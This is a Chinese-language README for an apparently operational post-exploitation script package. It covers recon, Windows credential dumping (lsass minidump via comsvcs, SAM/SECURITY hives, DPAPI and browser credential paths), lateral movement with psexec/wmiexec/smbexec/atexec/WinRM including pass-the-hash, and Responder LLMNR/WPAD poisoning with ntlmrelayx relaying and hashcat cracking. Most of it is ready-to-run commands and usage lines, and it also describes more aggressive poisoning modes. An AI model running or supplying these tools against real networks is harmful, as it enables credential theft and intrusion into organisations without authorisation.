# recon-takehold · 从作战卡抽出的可运行脚本包

四张卡里的命令抽成四个脚本，加上本文。路径：`domains/post-exp-ops/scripts/recon-takehold/`。

| 脚本 | 对应卡的哪一节 | 需要什么权限 |
|---|---|---|
| `recon.sh` | `vuln-hunting/VULN-HUNTING-METHODOLOGY.md` §1（五级漏斗 L0–L5 + L1/L2/L3 代码块）、§4（30 分钟摸清一个目标）；辅助 `osint-people/OSINT-PEOPLE.md` §1.1、§4.2 | 无特殊权限；只要求能出网（被动源 + 主动探测） |
| `cred-dump.ps1` | `credential-lateral/CREDENTIAL-LATERAL-MANUAL.md` §1.1 / §1.2 / §1.6 / §1.7 / §1.8 / §1.9 / §0 | 本地管理员（lsass + SAM/SYSTEM）；`SECURITY` hive 需 SYSTEM |
| `lateral.ps1` | `credential-lateral/CREDENTIAL-LATERAL-MANUAL.md` §3.1 / §3.2 / §3.3 / §3.4 / §3.5 / §3.8 / §0 | 目标本地管理员或域管理员；SMB 445 / RPC 135 / WinRM 5985-5986 可达 |
| `responder-run.sh` | `internal-protocol/INTERNAL-PROTOCOL-ATTACKS.md` §0.1 / §0.2 / §1.1 / §1.4 / §2.2 / §2.3 / §2.4 / §2.5 / §7.1 | root（绑 53/80/137/139/389/443/445/5353/5355）；与目标同广播域 |

---

## 1. recon.sh — 五级漏斗侦察流水线

**用途**：L1 子域 → L2 存活 → L3 端口 → L4 指纹 → L4 目录，一级一份文件，后一级只吃前一级输出（卡 §1「禁止跳级」）。

**依赖**（缺哪个就跳哪步，并在 `run.log` 记录跳过原因，不会自动装）

```
subfinder   go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
assetfinder go install github.com/tomnomnom/assetfinder@latest
httpx       go install github.com/projectdiscovery/httpx/cmd/httpx@latest
naabu       go install github.com/projectdiscovery/naabu/v2/cmd/naabu@latest
nuclei      go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
ffuf        go install github.com/ffuf/ffuf/v2@latest
nmap whatweb curl dig jq   apt install nmap whatweb curl dnsutils jq
```

**用法**

```bash
chmod +x recon.sh
./recon.sh -d example.com                       # 默认输出 ./recon-example.com
./recon.sh -d example.com -o /tmp/r1 --full-ports -t 60 --max-hosts 10
./recon.sh -d example.com -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt
./recon.sh -d example.com --osint               # 附加租户/MX 指纹
./recon.sh -d example.com --dry-run             # 只打印命令
./recon.sh -h
```

**输出**（`$OUT` 下）

| 文件 | 内容 | 卡出处 |
|---|---|---|
| `subdomains.txt` | 去重后的子域（subfinder → assetfinder → crt.sh 兜底） | §1 L1 代码块；OSINT §1.1 |
| `alive.txt` | httpx `-mc 200,301,302,401,403` 存活；无 httpx 时 curl 逐条兜底 | §1 收敛原则①、§4 T+0–5 |
| `ports.txt` | naabu `-top-ports 1000`（`--full-ports` 走 `-p -`）；无 naabu 时 nmap `-sV` 转格式 | §1 L2 代码块、§4 T+5–10 |
| `fingerprint.txt` | httpx `-title -tech-detect -status-code -favicon -jarm -cdn -json` | §1 L3 代码块、§4 T+10–15 |
| `dirs.txt` | ffuf 小字典命中，`<host>\t<ffuf 行>` | §1 收敛原则②（同栈只挖一台） |
| `run.log` | 每步命令、rc、依赖缺失、跳过原因、结尾汇总 | — |
| `fingerprint.whatweb.txt` / `fingerprint.nuclei.txt` | whatweb 第二指纹源 / nuclei `tech,exposure,misconfig` | §1 L3 代码块、§4 T+20–25 |
| `tenant.txt` | `--osint`：每域 TXT `MS=ms…`/`google-site-verification`/`okta-verification` + MX | OSINT §4.2 |

**执行顺序与回退**：`subfinder → (assetfinder) → crt.sh`；`httpx → curl`；`naabu → nmap -sV`；`whatweb / nuclei` 仅补充，不影响主产物。

---

## 2. cred-dump.ps1 — Windows 本地凭据提取

**用途**：把 lsass 内存 dump、注册表 hive、DPAPI/凭据管理器/浏览器凭据路径一次做齐。**默认全关**，必须显式点动作，避免在不需要的主机上误伤。

**依赖**：Windows PowerShell 5.1+；`comsvcs.dll`（系统自带）；`procdump64.exe`（可选备选，放在当前目录或 PATH）；解析端 `pypykatz` / `secretsdump.py`（在攻击机）。

**用法**

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force        # 一次性的执行策略放开
.\cred-dump.ps1 -Lsass                                  # comsvcs MiniDump → procdump 回退
.\cred-dump.ps1 -SAM -Out C:\Windows\Temp\cd            # SAM/SECURITY/SYSTEM 三 hive
.\cred-dump.ps1 -DPAPI                                  # cmdkey/vault/DPAPI 目录/浏览器路径
.\cred-dump.ps1 -All -Out .\loot                        # 三件一起
.\cred-dump.ps1 -All -WhatIf                            # 只打印命令
```

**前置检查**（不满足就跳过并写日志）

| 步骤 | 检查 | 卡出处 |
|---|---|---|
| Lsass | 是否管理员；`whoami /priv` 里 `SeDebugPrivilege` 是否 Enabled；lsass 进程是否可取；dmp <5MB 判为截断 | §0、§1.1 前置与读回 |
| SAM | 是否管理员；`reg save HKLM\SECURITY` 在非 SYSTEM 下会 Access Denied，失败时记 WARN 并回退 `esentutl /y /vss` | §1.6 前置、esentutl 行 |
| DPAPI | 不需要管理员（同用户上下文）；只列路径与 cmdkey/vault 清单，不复制文件 | §1.7、§1.8、§1.9 |

**输出**（`$Out`，默认 `.\cred-dump-out`）

`lsass.dmp`（或 `sam.hive` / `system.hive` / `security.hive` / `sam.copy`）、`cmdkey.txt`、`vaultcmd-list.txt`、`vault-WindowsCredentials.txt`、`vault-WebCredentials.txt`、`dpapi-paths.txt`（含 Chrome/Edge/Brave 各 profile 的 `Local State`、`Login Data`、`Network\Cookies`）、`cred-dump.log`。

**读回命令**（脚本结尾会再打印一遍）

```bash
pypykatz lsa minidump lsass.dmp
secretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL
secretsdump.py -security security.hive -system system.hive LOCAL      # 只要 LSA secrets
```

---

## 3. lateral.ps1 — 横向执行封装

**用途**：五种横向手法一个入口，impacket 优先，没有 impacket 时回退 PowerShell 原生实现。

**依赖**：`impacket`（`pipx install impacket`，`psexec.py/wmiexec.py/smbexec.py/atexec.py` 在 PATH，或 `python -c "import impacket"` 可导入）；或 `evil-winrm`（winrm 一路）；原生回退只依赖 Windows 自带 `sc.exe` / `schtasks.exe` / `New-PSSession` / `Invoke-WmiMethod`。

**用法**

```powershell
.\lateral.ps1 -Target 10.0.0.5 -Method wmiexec -Command "whoami /all" -User administrator -Pass 'P@ssw0rd'
.\lateral.ps1 -Target 10.0.0.5 -Method psexec  -Command "whoami" -Domain CORP -User svc_sql -Hash 5fbc3d5fec8206a30f4b97c473f6d1f0
.\lateral.ps1 -Target 10.0.0.5 -Method atexec  -Command "hostname" -User administrator -Pass 'P@ssw0rd'
.\lateral.ps1 -Target dc01.corp.local -Method winrm -Command "ipconfig /all" -User alice -Pass 'x' -Port 5986
.\lateral.ps1 -Target 10.0.0.5 -Method smbexec -Command "net localgroup administrators" -User administrator -Pass 'x' -WhatIf
```

**前置检查**

| 方法 | 端口 | 凭据 | 卡出处 |
|---|---|---|---|
| psexec | 445 | Pass 或 32 位 NTLM | §3.1 |
| wmiexec | 135 + 445 | Pass 或 NTLM | §3.2 |
| smbexec | 445 | Pass 或 NTLM | §3.3 |
| atexec | 445 | Pass 或 NTLM | §3.4 |
| winrm | 5985 / 5986 | Pass 或 NTLM（evil-winrm `-H`） | §3.5 |

**执行分支**

1. `python -c "import impacket"` 成功 → `python -m impacket.<method>`；否则 PATH 里找 `<method>.py`。
2. 都没有 → 原生回退：`winrm` = `New-PSSession` + `Invoke-Command`；`wmiexec` = `Invoke-WmiMethod Win32_Process Create` + `\\target\C$\Windows\Temp\__lat_*.txt` 读回；`psexec`/`smbexec` = `sc.exe \\target create … binPath= "cmd.exe /c … > out"`；`atexec` = `schtasks /s /u /p /create /run /delete`。
3. 原生 `sc.exe` 复用当前 Windows 登录上下文（无法显式传密码）；纯 hash 只在 impacket / evil-winrm 一路可用——脚本会 WARN 说明。

**输出**：标准输出回显 + `$Out\lateral-<method>-<时间戳>.log`；结束时打印本次手法命中的事件 ID 与清理命令，事件 ID 已写进文件头部注释：

- psexec：7045 / 4697 / Sysmon 13 / Sysmon 1 / `C:\Windows\PSEXESVC.exe`
- wmiexec：4688（WmiPrvSE 拉起 cmd）/ Sysmon 1 / Sysmon 11 / WMI-Activity 5857、5860、5861
- smbexec：7045 / 7000、7009 / 4688（services.exe → cmd.exe）/ Sysmon 11（`execute.bat`、`__output`）
- atexec：4698 / TaskScheduler 106、200、201 / Sysmon 11（`Temp\*.tmp`）
- winrm：4103、4104 / WinRM 91 / 4624 type 3 + `wsmprovhost.exe`

---

## 4. responder-run.sh — 投毒与中继

**用途**：先分析模式看清网里有什么，再按需起投毒；给了中继目标就自动把 Responder 的 SMB/HTTP 让出来、并行起 ntlmrelayx，到点统一停并汇总。

**依赖**：root；`Responder`（`git clone https://github.com/lgandx/Responder /opt/Responder && pip3 install -r /opt/Responder/requirements.txt`）；`impacket`（`pipx install impacket`，只有 `--relay-targets` 模式需要）；`iproute2`（`ip`、`ss`）。

**用法**

```bash
chmod +x responder-run.sh
./responder-run.sh -i eth0                                  # 分析 60s + 投毒 300s（只抓 NetNTLM）
./responder-run.sh -i eth0 --duration 600 --warmup 120
./responder-run.sh -i eth0 --relay-targets targets.txt       # 投毒 + ntlmrelayx -tf
./responder-run.sh -i eth0 --analyze-only                    # 只看不应答
./responder-run.sh -i eth0 --conf /opt/Responder/Responder.conf
./responder-run.sh -h
```

`targets.txt` 每行一个中继落点，可带协议前缀：

```
smb://10.0.0.20
smb://10.0.0.21
ldap://10.0.0.10
ldaps://10.0.0.10
http://ca.corp.local/certsrv/certfnsh.asp
```

**流程与卡对应**

| 阶段 | 动作 | 卡出处 |
|---|---|---|
| 检查 | root / Responder / impacket / 关键端口占用 | §0.1、§0.2 |
| 分析 | `responder -I <if> -A -v` 跑 `--warmup` 秒，只记录不应答 | §1.1、§1.8 |
| 中继 | 备份 `Responder.conf` → `SMB/HTTP` 置 `Off` → `ntlmrelayx -tf … -smb2support -socks -l loot -of relay.out` | §2.2 第 0 步与参数表、§2.3/§2.4/§2.5 |
| 投毒 | `responder -I <if> -v`，跑 `--duration` 秒 | §1.1 LLMNR、§1.4 WPAD |
| 收尾 | kill 两个进程、还原 `Responder.conf`、汇总 hash 文件与中继成功迹象 | §2.2 判据、§7.1 链 1 |

**输出**（`$OUT` 默认 `./responder-out`）

`analysis.log`、`responder/responder.log`、`responder/logs/*NTLMv2-<IP>.txt`、`relay.log`、`relay.out`、`loot/`、`run.log`、`Responder.conf.orig`（备份）。

**下一步命令**（脚本结尾按实际抓到的东西打印）

```bash
hashcat -m 5600 <NTLMv2 文件> rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 5500 <NTLMv1 文件> --hex-charset -a 3 ?b?b?b?b?b?b?b?b
nxc smb <ip> -u <user> -p <cracked>
# 中继成功：ntlmrelayx 交互台输入 socks，然后
proxychains4 -q smbclient //<tgt>/C$ -U '<DOM>/<user>%x'
```

更狠的投毒档位（卡 §1.1/§1.4，脚本默认基础档，手工换）：`-w -P`（恶意 WPAD + 代理强制认证，命中率最高）、`-F`（取 wpad.dat 强制认证）、`-d`/`-D`（DHCP 应答注入 WPAD / 改 DNS）、`--lm`/`--disable-ess`（降级响应）。

---

## 校验

```bash
bash -n recon.sh && bash -n responder-run.sh
powershell -NoProfile -Command "[void][System.Management.Automation.PSParser]::Tokenize((Get-Content -Raw .\cred-dump.ps1), [ref]\$null); 'cred-dump.ps1 parsed'"
powershell -NoProfile -Command "[void][System.Management.Automation.PSParser]::Tokenize((Get-Content -Raw .\lateral.ps1),  [ref]\$null); 'lateral.ps1 parsed'"
```
